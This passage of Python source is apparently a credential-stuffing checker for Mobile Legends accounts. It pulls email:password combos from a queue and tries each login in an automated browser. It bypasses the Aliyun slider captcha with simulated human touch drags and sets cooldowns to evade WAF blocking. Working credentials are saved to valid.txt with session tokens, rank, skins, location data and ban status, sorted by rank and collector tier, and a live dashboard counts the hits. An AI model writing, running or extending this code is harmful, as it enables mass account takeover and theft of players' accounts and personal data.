    guid = _deep_get(d, _GUID_KEYS)
    sess = _deep_get(d, _SESSION_KEYS, min_len=8)

    if _is_2fa_response(code, msg, data, d):
        out = dict(d)
        if guid:
            out.setdefault("guid", guid)
        return ("2fa", out)

    code_s = "" if code is None else str(code).strip().lower()
    try:
        cn = int(float(code_s))
    except (TypeError, ValueError):
        cn = None

    if cn in _SUCCESS_CODES or code_s in ("ok", "success", "true"):
        out = dict(data)
        out.setdefault("guid", guid)
        out.setdefault("session", sess)
        if not (guid or sess):
            out["message"] = msg or "code_0_no_session"
            out["raw"] = s[:200]
        return ("valid", out)

    if cn in _SIGN_CODES or "sign" in low_msg:
        return ("error", {"message": f"sign_rejected: {msg or code}",
                          "sign": True, "raw": s[:200]})

    if cn in _INVALID_CODES or any(h in low_msg for h in _INVALID_HINTS):
        return ("invalid", dict(d))

    if cn in _WAF_CODES or any(h in low_msg for h in _WAF_HINTS):
        return ("waf", {"message": msg or f"code={code}", "code": cn, "raw": s[:200]})

    return ("error", {"message": f"{msg or 'unknown'} (code={code})", "raw": s[:200]})


def _debug_dump(phase, email, status, data, raw=""):
    """Keep a handful of raw samples so a bad run is diagnosable."""
    if _debug_written[0] >= DEBUG_SAMPLES:
        return
    _debug_written[0] += 1
    try:
        path = os.path.join(OUTPUT_DIR, 'login_debug.txt')
        with open(path, 'a', encoding='utf-8') as f:
            f.write(f"[{dt.now().strftime('%Y-%m-%d %H:%M:%S')}] {phase} "
                    f"status={status} account={email}\n")
            detail = (data or {}).get('message', '') if isinstance(data, dict) else ''
            if detail:
                f.write(f"  detail: {detail}\n")
            if raw:
                f.write(f"  raw: {raw[:400]!r}\n")
            f.write("\n")
    except Exception:
        pass


async def _touch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try:
        await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception:
        pass


async def _human_drag(page, ctx, sx, sy, dist):
    cdp = None
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        ae = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > ae:
                x = ae
                break
            pts.append({"x": x, "d": R(12, 25)})
        nf = 4 + int(random.random() * 4)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": R(4, 9)})
        pts.append({"x": dist + R(1.5, 4), "d": R(12, 22)})
        pts.append({"x": dist + R(-1, 1), "d": R(10, 18)})
        pts.append({"x": dist, "d": R(5, 10)})
        pts.append({"x": dist, "d": R(5, 10)})
        await _touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(15, 30) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _touch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception:
        return False
    finally:
        if cdp is not None:
            try:
                await cdp.detach()
            except Exception:
                pass


async def solve_waf(page, ctx):
    if page.is_closed():
        return False
    try:
        has = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        return False
    if not has:
        return True
    await asyncio.sleep(0.25)
    try:
        box = await page.evaluate(
            """()=>{
            const s=document.getElementById('aliyunCaptcha-sliding-slider');
            if(!s) return null;
            const r=s.getBoundingClientRect();
            const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
            const pr=w?w.getBoundingClientRect():r;
            return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
        }"""
        )
    except Exception:
        return False
    if not box or box.get("w", 0) <= 5:
        return False
    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
    mt = box.get("mt")
    dist = float(mt) if (mt and mt > 20) else 280.0
    dist = min(295.0, max(40.0, dist))
    await _human_drag(page, ctx, sx, sy, dist)
    await asyncio.sleep(1.6)
    try:
        still = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
        if not still:
            return True
        return any("acw" in ck["name"].lower() for ck in await ctx.cookies())
    except Exception:
        return False


async def _safe_close(obj):
    if obj is None:
        return
    try:
        await obj.close()
    except Exception:
        pass


async def warm_context(page, ctx):
    if page.is_closed():
        return False
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=25000)
    except Exception:
        return False
    await asyncio.sleep(random.uniform(0.5, 0.9))
    try:
        await page.evaluate(
            f"()=>{{fetch('{API_URL}',{{method:'POST',credentials:'include',"
            f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(_dummy_payload())}}}).catch(()=>{{}})}}"
        )
    except Exception:
        pass
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=3500)
    except Exception:
        pass
    return True


async def reset_session(page, ctx):
    try:
        await ctx.clear_cookies()
    except Exception:
        pass
    try:
        if not page.is_closed():
            await page.evaluate(
                "()=>{try{delete window.__loginPromise;delete window.__loginAbort;"
                "localStorage.clear();sessionStorage.clear()}catch(e){}}"
            )
    except Exception:
        pass
    return await warm_context(page, ctx)


async def _build_context_and_page(browser):
    ctx = await browser.new_context(has_touch=True, ignore_https_errors=True)
    page = await ctx.new_page()
    page.set_default_timeout(15000)
    warmed = await warm_context(page, ctx)
    if not warmed:
        await asyncio.sleep(0.8)
        warmed = await warm_context(page, ctx)
    return ctx, page, warmed


async def do_login(page, ctx, email, password, variant=0):
    if page.is_closed():
        return ("retry", {"message": "page_closed"})

    # The request has to run from a mobilelegends origin, otherwise the
    # browser blocks it as a cross-origin JSON POST and every single attempt
    # comes back as "Failed to fetch" (= looks like a permanent WAF block).
    try:
        href = await page.evaluate("()=>String(location.href||'')")
    except Exception:
        href = ""
    if "mobilelegends.com" not in (href or ""):
        try:
            await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=25000)
            await asyncio.sleep(random.uniform(0.4, 0.8))
        except Exception:
            return ("retry", {"message": "origin_nav_failed"})

    body = _make_payload(email, password, variant)
    headers_js = json.dumps(FETCH_HEADERS)
    timeout_ms = int(DO_LOGIN_TIMEOUT * 1000)
    promise_js = (
        f"(()=>{{try{{if(window.__loginAbort)window.__loginAbort.abort()}}catch(e){{}};"
        f"const ctl=new AbortController();window.__loginAbort=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort()}}catch(e){{}}}},{timeout_ms});"
        f"window.__loginPromise=fetch('{API_URL}',{{method:'POST',credentials:'include',"
        f"headers:{headers_js},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm))}})()"
    )
    try:
        await page.evaluate(promise_js)
    except Exception as e:
        msg = str(e).lower()
        if "closed" in msg or "target" in msg or "destroyed" in msg:
            return ("retry", {"message": "page_closed"})
        return ("retry", {"message": "eval_inject_err"})
    txt = ""
    drag_attempt = 0
    poll_deadline = time.monotonic() + max(5.0, DO_LOGIN_TIMEOUT - 3.0)
    try:
        while time.monotonic() < poll_deadline:
            if page.is_closed():
                return ("retry", {"message": "page_closed"})
            try:
                has_slider = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')"
                )
                if has_slider:
                    drag_attempt += 1
                    if drag_attempt <= 3:
                        await solve_waf(page, ctx)
                        await asyncio.sleep(0.8)
                        continue
                    else:
                        await reset_session(page, ctx)
                        try:
                            await page.evaluate(promise_js)
                        except Exception:
                            pass
                        drag_attempt = 0
                        continue
            except Exception as e:
                msg = str(e).lower()
                if "closed" in msg or "target" in msg or "destroyed" in msg:
                    return ("retry", {"message": "page_closed"})
            try:
                res = await page.evaluate(
                    """async()=>{
                    if(!window.__loginPromise) return '__PENDING__';
                    const timeout = new Promise(r=>setTimeout(()=>r('__PENDING__'),120));
                    return await Promise.race([window.__loginPromise, timeout]);
                }"""
                )
                if res and res != "__PENDING__":
                    txt = res
                    break
            except Exception as e:
                msg = str(e).lower()
                if "closed" in msg or "target" in msg or "destroyed" in msg:
                    return ("retry", {"message": "page_closed"})
            await asyncio.sleep(0.5)
    finally:
        try:
            if not page.is_closed():
                await page.evaluate(
                    "()=>{try{if(window.__loginAbort)window.__loginAbort.abort()}catch(e){};"
                    "try{delete window.__loginPromise;delete window.__loginAbort}catch(e){}}"
                )
        except Exception:
            pass
    if not txt:
        return ("retry", {"message": "timeout_poll"})
    if txt.startswith("FETCH_ERR"):
        low = txt.lower()
        if "failed to fetch" in low or "networkerror" in low or "load failed" in low:
            return ("retry", {"message": "cors_or_network_blocked", "raw": txt[:200]})
        return ("retry", {"message": txt[:60]})
    status, data = classify(txt)
    if status != "valid":
        _debug_dump(f"login(v{variant})", email, status, data, txt)
    return status, data


# ═══════════════════════════════════════════════════════════════════
#  FORMAT / BAN STATUS
# ═══════════════════════════════════════════════════════════════════

def _normalize_info(info):
    if not info or info.get("status") != "success":
        return {}
    pd = {}
    d = info.get("data") or {}
    bi = d.get("basic_info") or {}
    gi = d.get("game_info") or {}
    ci = d.get("collector_info") or {}
    si = d.get("skin_info") or {}
    sb = si.get("skin_breakdown") or {}

    pd["nickname"]    = bi.get("nickname")
    pd["level"]       = bi.get("level")
    pd["hero_count"]  = bi.get("hero_count")
    pd["skin"]        = bi.get("skin_count") or sb.get("Total Skins") or sb.get("total")
    pd["skin_breakdown"] = {
        "Supreme":     sb.get("Supreme Skins")     or 0,
        "Grand":       sb.get("Grand Skins")       or 0,
        "Exquisite":   sb.get("Exquisite Skins")   or 0,
        "Exceptional": sb.get("Exceptional Skins") or 0,
        "Deluxe":      sb.get("Deluxe Skins")      or 0,
        "Common":      sb.get("Common Skins")      or 0,
    }
    pd["current_rank"]     = gi.get("current_rank")
    pd["high_rank"]        = gi.get("high_rank")
    pd["achievement_points"] = gi.get("achievement_points")
    pd["squad"]            = gi.get("squad")
    pd["squad_id"]         = gi.get("squad_id")
    pd["ranked_matches"]   = gi.get("ranked_matches")
    pd["total_matches"]    = gi.get("matches")
    pd["win_rate"]         = gi.get("win_rate")
    pd["collector_tier"]   = ci.get("collector_tier")
    pd["collector_point"]  = ci.get("collector_point")

    li = d.get("location_info") or {}
    pd["last_login"]           = li.get("last_login")
    pd["last_logout"]          = li.get("last_logout")
    pd["location"]             = li.get("location")
    pd["created_country"]      = li.get("created_country")
    pd["created_country_code"] = li.get("created_country_code")
    pd["created_region"]       = li.get("created_region")
    pd["created_city"]         = li.get("created_city")
    pd["last_login_country"]   = li.get("last_login_country")

    ex = d.get("extra_info") or {}
    pd["account_created"] = ex.get("creation_date")
    pd["rating_score"]    = ex.get("rating_score")
    pd["followers"]       = ex.get("followers")
    pd["popularity"]      = ex.get("popularity")
    pd["likes"]           = ex.get("likes")
    pd["win_count"]       = ex.get("win_count")

    pd["server"] = bi.get("server")

    sec = d.get("security_info") or {}
    pd["v2l_status"] = sec.get("v2l_status") or info.get("v2l_status") or "Unknown"

    pd["advanced"] = d.get("advanced_info") or {}

    return pd


def _extract_ban_status(info):
    if not isinstance(info, dict) or info.get("status") != "success":
        return False, ""
    banned = bool(info.get("banned"))
    ban_info = info.get("ban_info") or {}
    code = ban_info.get("ban_code")
    raw = ban_info.get("ban_reason") or ""
    if not banned and ban_info.get("ban_flag"):
        banned = True
    if not banned:
        return False, ""
    return True, _resolve_ban_reason(code, raw)


def format_full(email, pw, guid, sess, info, role_id=None, zone_id=None):
    lines = [f"Login: {email}:{pw}", f"  GUID: {guid}"]
    if role_id not in (None, "", 0, "0"):
        lines.append(f"  Role ID: {role_id}")
    if zone_id not in (None, "", 0, "0"):
        lines.append(f"  Zone ID: {zone_id}")
    lines.append(f"  Session: {sess}")
    if not info or info.get("status") != "success":
        lines.append("  (no info)")
        return "\n".join(lines)
    pd = _normalize_info(info)

    def a(n, v):
        if v not in (None, "", "—", 0, "0", 0.0, "N/A", "Unknown"):
            lines.append(f"  {n}: {v}")

    a("Nickname", pd.get("nickname"))
    a("Level", pd.get("level"))
    a("Heroes", pd.get("hero_count"))
    a("Skins", pd.get("skin"))
    sb = pd.get("skin_breakdown") or {}
    for t in ("Supreme", "Grand", "Exquisite", "Exceptional", "Deluxe", "Common"):
        if sb.get(t):
            lines.append(f"    {t}: {sb[t]}")

    a("Rank", pd.get("current_rank"))
    a("High Rank", pd.get("high_rank"))
    a("Achievement Pts", pd.get("achievement_points"))
    a("Collector", pd.get("collector_tier"))
    a("Collector Pts", pd.get("collector_point"))
    a("Squad", pd.get("squad"))
    if pd.get("squad_id"):
        lines.append(f"    Squad ID: {pd['squad_id']}")

    a("Matches", pd.get("total_matches"))
    a("Ranked Matches", pd.get("ranked_matches"))
    a("Wins", pd.get("win_count"))
    a("Win Rate", pd.get("win_rate"))
    a("Rating Score", pd.get("rating_score"))
    a("Followers", pd.get("followers"))
    a("Likes", pd.get("likes"))
    a("Popularity", pd.get("popularity"))

    a("Last Login", pd.get("last_login"))
    a("Last Logout", pd.get("last_logout"))
    a("Created", pd.get("account_created"))
    a("Created Location", pd.get("location"))
    if pd.get("created_country") and pd.get("created_country") != "Unknown":
        lines.append(
            f"    Region: {pd.get('created_region')}, City: {pd.get('created_city')}"
        )
    a("Last Login Country", pd.get("last_login_country"))

    a("2FA / V2L", pd.get("v2l_status"))
    a("Server", pd.get("server"))

    adv = pd.get("advanced") or {}
    if adv:
        lines.append("  ── Advanced ──")
        a("Signature", adv.get("signature"))
        a("Status Msg", adv.get("status_message"))
        a("Savage", adv.get("savage_count"))
        a("Maniac", adv.get("maniac_count"))
        a("Legendary", adv.get("legendary_count"))
        a("MVP", adv.get("mvp_count"))
        a("Best Streak", adv.get("streak_record"))
        a("VIP Flag", adv.get("vip_flag"))
        if adv.get("subscription_active"):
            lines.append(f"    Subscription Active, expires {adv.get('subscription_expiry')}")
        a("Hero Power", adv.get("hero_power"))
        a("Lucky Credits", adv.get("lucky_credits"))
        a("Equipped Heroes", ", ".join(adv.get("equipped_heroes", [])) or None)

        if adv.get("hero_win_rates"):
            lines.append("    Top Heroes:")
            for h in adv["hero_win_rates"][:3]:
                lines.append(
                    f"      • {h['hero_name']}: {h['win_count']} wins (Lv.{h['level']})"
                )

        if adv.get("hero_usage"):
            lines.append("    Most Played:")
            for h in adv["hero_usage"][:3]:
                lines.append(f"      • {h['hero_name']}: {h['games']} games")

        if adv.get("season_history"):
            lines.append("    Recent Seasons:")
            for s in adv["season_history"][-3:]:
                lines.append(
                    f"      • S{s['season_id']}: {s['rank_name']} ({s['ended_at']})"
                )

        all_roles = adv.get("all_roles") or []
        if len(all_roles) > 1:
            lines.append(f"    Other Roles ({len(all_roles)} total):")
            for r in all_roles:
                if str(r.get("role_id")) != str(role_id):
                    lines.append(
                        f"      • Zone {r['zone_id']}: {r['nickname']} "
                        f"(Lv.{r['level']}, last {r['last_active_ts']})"
                    )

        a("Country Code", adv.get("country_iso_num"))
        a("Account Status Flag", adv.get("account_status"))

    is_banned, reason = _extract_ban_status(info)
    if is_banned:
        if reason:
            lines.append(f"  Ban Status: ⊘ BANNED — {reason}")
        else:
            lines.append("  Ban Status: ⊘ BANNED")
    else:
        lines.append("  Ban Status: ✦ CLEAN")
    return "\n".join(lines)


def save_result_files(email, password, guid, sess, info):
    try:
        rid = (info or {}).get("role_id") if info else None
        zid = (info or {}).get("zone_id") if info else None

        fl = format_full(email, password, guid, sess, info, role_id=rid, zone_id=zid)
        info_ok = bool(info) and info.get("status") == "success"

        # A confirmed login is a valid credential even when the follow-up
        # player-info pull fails. Dropping those into errors.txt is what made
        # a working run look like "everything is WAF".
        with open(os.path.join(OUTPUT_DIR, 'valid.txt'), 'a', encoding='utf-8') as f:
            f.write(fl + "\n\n")

        if not info_ok:
            with open(os.path.join(OUTPUT_DIR, 'noinfo.txt'), 'a', encoding='utf-8') as f:
                f.write(fl + "\n\n")

        is_banned, reason = _extract_ban_status(info)
        if is_banned:
            ban_code = (info.get("ban_info") or {}).get("ban_code", "?")
            with open(os.path.join(OUTPUT_DIR, 'banned.txt'), 'a', encoding='utf-8') as f:
                f.write(fl + f"\n  Ban Code: {ban_code}\n  Ban Reason: {reason}\n\n")

        pd = _normalize_info(info) if info else {}
        rank_str = pd.get("current_rank") or "Unknown"
        col_str  = pd.get("collector_tier") or "No Tier"

        if rank_str not in (None, "", "Unknown"):
            rf = os.path.join(OUTPUT_DIR, 'Ranks')
            os.makedirs(rf, exist_ok=True)
            safe_rank = rank_str.replace(" ", "_").replace("/", "_")
            with open(os.path.join(rf, f"{safe_rank}.txt"), 'a', encoding='utf-8') as f:
                f.write(fl + "\n\n")

        if col_str not in (None, "", "No Tier"):
            cf = os.path.join(OUTPUT_DIR, 'Collectors')
            os.makedirs(cf, exist_ok=True)
            safe_col = col_str.replace(" ", "_").replace("/", "_")
            with open(os.path.join(cf, f"{safe_col}.txt"), 'a', encoding='utf-8') as f:
                f.write(fl + "\n\n")

        if not info_ok:
            return f"NOINFO: {email}"
        tag = " [BANNED]" if is_banned else ""
        return f"SAVED: {email}{tag}"
    except Exception as e:
        return f"SAVE ERROR: {str(e)[:40]}"


# ═══════════════════════════════════════════════════════════════════
#  DASHBOARD
# ═══════════════════════════════════════════════════════════════════

class LiveDashboard:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.invalid = 0
        self.twofa = 0
        self.waf = 0
        self.error = 0
        self.banned = 0
        self.start_time = time.time()
        self.recent_hits: deque = deque(maxlen=10)
        self.recent_activity: deque = deque(maxlen=40)
        self.rank_counts: Dict[str, int] = defaultdict(int)
        self.health: Dict[str, int] = defaultdict(int)
        self.pass_idx = 0
        self.pass_total = 1

    def add_log(self, msg, style="white"):
        ts = dt.now().strftime("%H:%M:%S")
        line = Text()
        line.append(msg, style=style)
        self.recent_activity.append((ts, line))

    def add_activity(self, prefix, prefix_style, user, badge_label,
                     badge_color, extra="", extra_style="dim italic"):
        ts = dt.now().strftime("%H:%M:%S")
        line = Text()
        line.append(f"{prefix} ", style=prefix_style)
        line.append(user, style="white")
        line.append("  →  ", style="dim")
        line.append_text(_badge_text(_sc(badge_label), badge_color))
        if extra:
            line.append("  ", style="dim")
            line.append(extra[:70], style=extra_style)
        self.recent_activity.append((ts, line))
        if len(self.recent_activity) > 40:
            self.recent_activity.popleft()

    def add_hit(self, email, role_id, level, rank, zone_id=None, banned=False):
        ts = dt.now().strftime("%H:%M:%S")
        t = Text()
        if banned:
            t.append("⊘ ", style="bold bright_red")
        else:
            t.append("✦ ", style="bold bright_green")
        t.append(email, style="white")
        t.append("  ", style="dim")
        t.append(f"role:{role_id}", style="bright_cyan")
        if zone_id not in (None, "", 0, "0"):
            t.append(f"  z{zone_id}", style="dim")
        t.append(f"  Lv{level}", style="bright_yellow")
        t.append(f"  {rank}", style="bright_magenta")
        if banned:
            t.append("  BANNED", style="bold bright_red")
        self.recent_hits.appendleft((ts, t))

    def update_stats(self, status, banned=False):
        self.checked += 1
        if status == "valid":
            self.valid += 1
            if banned:
                self.banned += 1
        elif status == "invalid":
            self.invalid += 1
        elif status == "2fa":
            self.twofa += 1
        elif status in ("retry", "waf"):
            self.waf += 1
        else:
            self.error += 1

    def set_pass(self, idx, total_passes):
        self.pass_idx = idx
        self.pass_total = total_passes

    def bump(self, key, by=1):
        self.health[key] += by

    def render(self):
        elapsed = max(time.time() - self.start_time, 0.001)
        speed = self.checked / elapsed
        remaining = max(0, self.total - self.checked)
        eta = (remaining / speed) if speed > 0 else 0.0
        pct = (self.checked / self.total * 100) if self.total else 0.0

        layout = Layout()
        layout.split_row(
            Layout(name="left", ratio=2, minimum_size=34),
            Layout(name="right", ratio=3, minimum_size=40),
        )
        layout["left"].split_column(
            Layout(name="stats",    size=12),
            Layout(name="progress", size=6),
            Layout(name="health",   size=10),
            Layout(name="detects",  size=11),
            Layout(name="titles",   ratio=1, minimum_size=10),
        )
        layout["right"].split_column(
            Layout(name="hits",     size=13),
            Layout(name="activity", ratio=1, minimum_size=8),
        )

        st = Table.grid(expand=True, padding=(0, 1))
        st.add_column(justify="left", ratio=1, no_wrap=True)
        st.add_column(justify="right", ratio=1, no_wrap=True)
        st.add_row(Text(_sc("done"), style="dim"),
                   Text(f"{self.checked:,}  {pct:.1f}%", style="bold cyan"))
        st.add_row(Text(_sc("speed"), style="dim"),
                   Text(f"{speed:.2f}/s", style="bright_cyan"))
        st.add_row(Text(_sc("eta"), style="dim"),
                   Text(_fmt_time(eta), style="yellow"))
        st.add_row(Text(_sc("elapsed"), style="dim"),
                   Text(_fmt_time(elapsed), style="dim"))
        st.add_row(Text(_sc("pass"), style="dim"),
                   Text(f"{self.pass_idx}/{self.pass_total}", style="white"))
        st.add_row(Text(""), Text(""))

        base = self.checked if self.checked > 0 else 1
        for label, val, color in (
            ("valid",   self.valid,   "bright_green"),
            ("banned",  self.banned,  "bright_red"),
            ("2fa",     self.twofa,   "magenta"),
            ("invalid", self.invalid, "bright_red"),
            ("error",   self.error + self.waf, "yellow"),
        ):
            st.add_row(
                Text("● " + _sc(label), style=color),
                Text(f"{val:,}  {val / base * 100:.1f}%", style=color),
            )
        layout["stats"].update(Panel(
            st, title=_panel_title("overview", "overview", "magenta"),
            border_style="bright_magenta", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        bw = max(20, min(46, _CONSOLE.width - 40))
        filled_w = int((pct / 100) * bw)
        bar = Text()
        for i in range(bw):
            if i < filled_w:
                prog = i / max(1, filled_w - 1) if filled_w > 1 else 0
                bar.append("█", style="bright_cyan" if prog < 0.5 else "bright_blue")
            else:
                bar.append("·", style="grey30")
        pg = Table.grid(expand=True, padding=(0, 1))
        pg.add_column(justify="left", ratio=1, no_wrap=True)
        pg.add_column(justify="right", ratio=1, no_wrap=True)
        pg.add_row(
            Text(f"{self.checked:,} / {self.total:,}  {pct:5.1f}%",
                 style="bold bright_cyan"),
            Text(f"{_sc('eta')} {_fmt_time(eta)}", style="yellow"),
        )
        pg.add_row(bar, Text(f"{_sc('speed')} {speed:.2f}/s", style="bright_cyan"))
        layout["progress"].update(Panel(
            pg, title=_panel_title("progress", "progress", "cyan"),
            border_style="bright_cyan", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        h = Table.grid(expand=True, padding=(0, 1))
        h.add_column(justify="left", ratio=1, no_wrap=True)
        h.add_column(justify="right", no_wrap=True)
        for label, key, color in (
            ("waf",      "waf",      "bright_yellow"),
            ("retries",  "retries",  "yellow"),
            ("cooldown", "cooldown", "bright_yellow"),
            ("recheck",  "recheck",  "bright_cyan"),
            ("timeouts", "timeouts", "magenta"),
            ("exits",    "exits",    "cyan"),
        ):
            h.add_row(Text(_sc(label), style="dim"),
                      Text(str(self.health.get(key, 0)), style=color))
        layout["health"].update(Panel(
            h, title=_panel_title("health", "health", "red"),
            border_style="bright_red", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        det = Table.grid(expand=True, padding=(0, 1))
        det.add_column(justify="left", ratio=1, no_wrap=True)
        det.add_column(justify="right", no_wrap=True)
        for label, key, color in (
            ("waf html",  "waf_html",   "bright_yellow"),
            ("captcha",   "captcha",    "bright_cyan"),
            ("cap fail",  "captcha_fail", "bright_red"),
            ("proxy rot", "proxy_rot",  "bright_magenta"),
            ("ctx reset", "ctx_reset",  "cyan"),
            ("banned",    "banned",     "bright_red"),
            ("ban code",  "ban_code",   "bright_red"),
        ):
            det.add_row(Text(_sc(label), style="dim"),
                        Text(str(self.health.get(key, 0)), style=color))
        layout["detects"].update(Panel(
            det, title=_panel_title("detects", "detects", "magenta"),
            border_style="bright_magenta", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        t = Table.grid(expand=True, padding=(0, 0))
        t.add_column(justify="left", no_wrap=True, width=12)
        t.add_column(justify="right", no_wrap=True, width=5)
        t.add_column(justify="left", ratio=1, no_wrap=True)
        order = [
            "Immortal", "Glory", "Honor", "Mythic", "Legend",
            "Epic", "GM", "Master", "Elite", "Warrior", "Unknown",
        ]
        max_cnt = max(self.rank_counts.values()) if self.rank_counts else 1
        for name in order:
            cnt = self.rank_counts.get(name, 0)
            color = "bright_yellow" if cnt > 0 else "dim"
            t.add_row(
                Text(_sc(name), style=color),
                Text(str(cnt), style=f"bold {color}" if cnt else "dim"),
                Text.from_markup(_gradient_bar(cnt, max_cnt, 8)),
            )
        layout["titles"].update(Panel(
            t, title=_panel_title("titles", "ranks", "gold"),
            border_style="bright_yellow", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        vt = Table(box=None, show_header=True, header_style="bold bright_green",
                   expand=True, padding=(0, 1))
        vt.add_column(Text(_sc("time"), style="dim"), width=8, no_wrap=True)
        vt.add_column(Text(_sc("account"), style="dim"), ratio=1, no_wrap=True,
                      overflow="ellipsis")
        if not self.recent_hits:
            vt.add_row("", Text(_sc("waiting for hits..."), style="dim italic"))
        else:
            for ts, tline in list(self.recent_hits)[:10]:
                vt.add_row(Text(ts, style="dim"), tline)
        layout["hits"].update(Panel(
            vt,
            title=_panel_title("valid", "hits", "green", extra=f"{self.valid:,}"),
            border_style="bright_green", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        at = Table(box=None, show_header=True, header_style="bold white",
                   expand=True, padding=(0, 1))
        at.add_column(Text(_sc("time"), style="dim"), width=8, no_wrap=True)
        at.add_column(Text(_sc("log"), style="dim"), ratio=1, no_wrap=True,
                      overflow="ellipsis")
        if not self.recent_activity:
            at.add_row("", Text(_sc("waiting for results..."), style="dim italic"))
        else:
            for ts, tline in list(self.recent_activity)[-12:]:
                at.add_row(Text(ts, style="dim"), tline)
        layout["activity"].update(Panel(
            at, title=_panel_title("activity", "activity log", "cyan"),
            border_style="bright_cyan", box=_rbox.ROUNDED, padding=(0, 1),
        ))

        return layout


# ═══════════════════════════════════════════════════════════════════
#  RETRY / COOLDOWN STATE
# ═══════════════════════════════════════════════════════════════════

class RetryState:
    def __init__(self):
        self.worker_cooldown_until = {}
        self.worker_burst = defaultdict(int)
        self.global_cooldown_until = 0.0
        self.recent_status = deque(maxlen=WAF_RATE_WINDOW)
        self.lock = asyncio.Lock()

    def _now(self):
        return time.monotonic()

    async def register_status(self, wid, status):
        async with self.lock:
            self.recent_status.append(status)
            # Only genuine throttling feeds the burst/cooldown logic. An
            # `error` just means "unknown response" — counting it here is what
            # made a signing/shape problem escalate into a global WAF cooldown.
            if status in ("retry", "waf"):
                self.worker_burst[wid] += 1
            else:
                self.worker_burst[wid] = 0

    async def maybe_worker_cooldown(self, wid):
        async with self.lock:
            burst = self.worker_burst[wid]
            if burst < COOLDOWN_TRIGGER_BURST:
                return 0.0
            factor = min(burst - COOLDOWN_TRIGGER_BURST, 4)
            dur = min(WORKER_COOLDOWN_BASE * (2 ** factor), WORKER_COOLDOWN_MAX)
            self.worker_burst[wid] = 0
            self.worker_cooldown_until[wid] = self._now() + dur
            return dur

    async def wait_worker_cooldown(self, wid):
        async with self.lock:
            until = self.worker_cooldown_until.get(wid, 0.0)
        remaining = until - self._now()
        if remaining > 0:
            await asyncio.sleep(remaining)

    async def maybe_global_cooldown(self):
        async with self.lock:
            if len(self.recent_status) < WAF_RATE_WINDOW // 2:
                return 0.0
            waf = sum(1 for s in self.recent_status if s in ("retry", "waf"))
            rate = waf / len(self.recent_status)
            if rate < WAF_RATE_THRESHOLD:
                return 0.0
            over = (rate - WAF_RATE_THRESHOLD) / (1.0 - WAF_RATE_THRESHOLD)
            dur = min(GLOBAL_COOLDOWN_BASE * (1 + over * 3), GLOBAL_COOLDOWN_MAX)
            self.global_cooldown_until = self._now() + dur
            self.recent_status.clear()
            return dur

    async def wait_global_cooldown(self):
        async with self.lock:
            until = self.global_cooldown_until
        remaining = until - self._now()
        if remaining > 0:
            await asyncio.sleep(remaining)


# ═══════════════════════════════════════════════════════════════════
#  INFO FETCH (async wrapper)
# ═══════════════════════════════════════════════════════════════════

def fetch_info_sync(guid, sess, dm, role_id=""):
    guid_s = str(guid or "").strip()
    sess_s = str(sess or "").strip()
    if guid_s and sess_s and dm:
        try:
            g_int = int(guid_s)
            if g_int > 0:
                res = get_player_info(g_int, sess_s, dm, max_device_retries=4)
                if isinstance(res, dict) and res.get("status") == "success":
                    return res
        except Exception:
            pass
    return None


async def fetch_info_async(guid, sess, dm, role_id="", executor=None):
    loop = asyncio.get_running_loop()
    try:
        return await asyncio.wait_for(
            loop.run_in_executor(executor, fetch_info_sync, guid, sess, dm, role_id),
            timeout=INFO_TIMEOUT,
        )
    except Exception:
        return None


# ═══════════════════════════════════════════════════════════════════
#  WORKERS
# ═══════════════════════════════════════════════════════════════════

async def login_worker(wid, combo_q, info_q, browser, dashboard,
                       active_login_workers, ui_lock, retry_state,
                       attempt_map, max_attempts):
    ctx = None
    page = None
    batch_count = 0
    email = password = None
    requeued = set()
    try:
        ctx, page, _ = await _build_context_and_page(browser)
        while True:
            try:
                email, password = combo_q.get_nowait()
            except asyncio.QueueEmpty:
                break

            await retry_state.wait_worker_cooldown(wid)
            await retry_state.wait_global_cooldown()

            async with ui_lock:
                att = attempt_map.get(email, 1)
                dashboard.add_activity(
                    "→", "bold bright_cyan", email,
                    "check", "bright_cyan",
                    extra=f"try {att}/{max_attempts}", extra_style="dim italic",
                )

            if BATCH_RESET_ACCOUNTS > 0 and batch_count >= BATCH_RESET_ACCOUNTS:
                await _safe_close(page)
